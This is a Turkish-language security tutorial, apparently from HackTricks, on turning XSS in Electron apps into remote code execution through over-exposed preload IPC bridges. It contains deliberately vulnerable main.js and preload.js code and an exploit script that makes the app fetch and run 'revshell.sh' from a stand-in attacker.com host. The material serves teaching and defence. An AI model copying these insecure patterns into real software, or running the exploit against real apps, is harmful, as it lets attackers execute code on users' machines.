# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-ipc"></span>IPC üzerinden Electron contextIsolation RCE

{{#include ../../banners/hacktricks-training.md}}

Bağlam yalıtımı, güvenli olmayan bir preload köprüsünü güvenli hâle getirmez. Bir preload, renderer içeriğine ayrıcalıklı IPC erişimi sunuyorsa XSS veya ele geçirilmiş bir renderer bu köprüyü çağırabilir; RCE riski, ilgili ana süreç işleyicisinin doğrulama ve yeteneklerine bağlıdır. Electron, her işlem için dar kapsamlı tek bir yöntem sunulmasını, IPC gönderenlerinin doğrulanmasını ve ham IPC ilkelerinin hiçbir zaman dışarı açılmamasını önerir.<sup>[[3]](#references)[[4]](#references)</sup>

**Bu örneklerin çoğu buradan alınmıştır** [**https://www.youtube.com/watch?v=xILfQGkLXQo**](https://www.youtube.com/watch?v=xILfQGkLXQo). Daha fazla bilgi için videoyu izleyin.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="example-0"></span>Örnek 0

Örnek: [https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21) (Bu slaytlarda MS Teams'in XSS'ten RCE'ye nasıl geçiş yaptığına dair örneğin tamamını bulabilirsiniz; bu yalnızca çok temel bir örnektir):<sup>[[2]](#references)</sup>

<figure><img src="../../images/image (9) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="example-1"></span>Örnek 1

`main.js` dosyasının `getUpdate` olayını nasıl dinlediğine ve iletilen herhangi bir URL'yi **indirip çalıştırdığına** bakın.\
`preload.js` dosyasının ana süreçten gelen tüm IPC olaylarını nasıl **dışarı açtığına** da bakın.

```javascript
// Part of code of main.js
ipcMain.on("getUpdate", (event, url) => {
  console.log("getUpdate: " + url)
  mainWindow.webContents.downloadURL(url)
  mainWindow.download_url = url
})

mainWindow.webContents.session.on(
  "will-download",
  (event, item, webContents) => {
    console.log("downloads path=" + app.getPath("downloads"))
    console.log("mainWindow.download_url=" + mainWindow.download_url)
    url_parts = mainWindow.download_url.split("/")
    filename = url_parts[url_parts.length - 1]
    mainWindow.downloadPath = app.getPath("downloads") + "/" + filename
    console.log("downloadPath=" + mainWindow.downloadPath)
    // Set the save path, making Electron not to prompt a save dialog.
    item.setSavePath(mainWindow.downloadPath)

    item.on("updated", (event, state) => {
      if (state === "interrupted") {
        console.log("Download is interrupted but can be resumed")
      } else if (state === "progressing") {
        if (item.isPaused()) console.log("Download is paused")
        else console.log(`Received bytes: ${item.getReceivedBytes()}`)
      }
    })

    item.once("done", (event, state) => {
      if (state === "completed") {
        console.log("Download successful, running update")
        fs.chmodSync(mainWindow.downloadPath, 0755)
        var child = require("child_process").execFile
        child(mainWindow.downloadPath, function (err, data) {
          if (err) {
            console.error(err)
            return
          }
          console.log(data.toString())
        })
      } else console.log(`Download failed: ${state}`)
    })
  }
)
```

```javascript
// Part of code of preload.js
window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```

Exploit:

```html
<script>
  electronSend("getUpdate", "https://attacker.com/path/to/revshell.sh")
</script>
```

## <span class="translation-source-anchor" id="example-2"></span>Örnek 2

Preload, şema ve hedef doğrulaması yapmadan `shell.openExternal` metodunu dışarı açarsa renderer tarafından kontrol edilen girdiler, kayıtlı harici işleyicileri başlatabilir. Bunun kod yürütülmesine yol açıp açmayacağı platforma, yüklü işleyicilere, şemaya ve Electron sürümüne bağlıdır; bunu, beklenen `https:` hedeflerinin açık bir izin listesiyle sınırlandırın.<sup>[[3]](#references)</sup>

```javascript
// Part of preload.js code
window.electronOpenInBrowser = (url) => {
  shell.openExternal(url)
}
```

## <span class="translation-source-anchor" id="example-3"></span>Örnek 3

Preload, ana süreçle sınırsız iletişim kurulmasına izin veriyorsa bir XSS, rastgele kanal adları ve veriler gönderebilir. Etki, kayıtlı IPC işleyicilerine ve bunların yetkilendirme kontrollerine bağlıdır.

```javascript
window.electronListen = (event, cb) => {
  ipcRenderer.on(event, cb)
}

window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```


## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [XSS ve RCE ile Modern Masaüstü Uygulamalarını Hackleme Atölyesi](https://www.youtube.com/watch?v=xILfQGkLXQo)
- [2] [Microsoft Teams'i Nasıl Hackledim ve Pwn2Own'da 150.000 Dolar Kazandım](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own)
- [3] [Electron — Güvenlik kontrol listesi](https://www.electronjs.org/docs/latest/tutorial/security)
- [4] [Electron — Bağlam yalıtımı ve güvenli API sunumu](https://www.electronjs.org/docs/latest/tutorial/context-isolation)

{{#include ../../banners/hacktricks-training.md}}
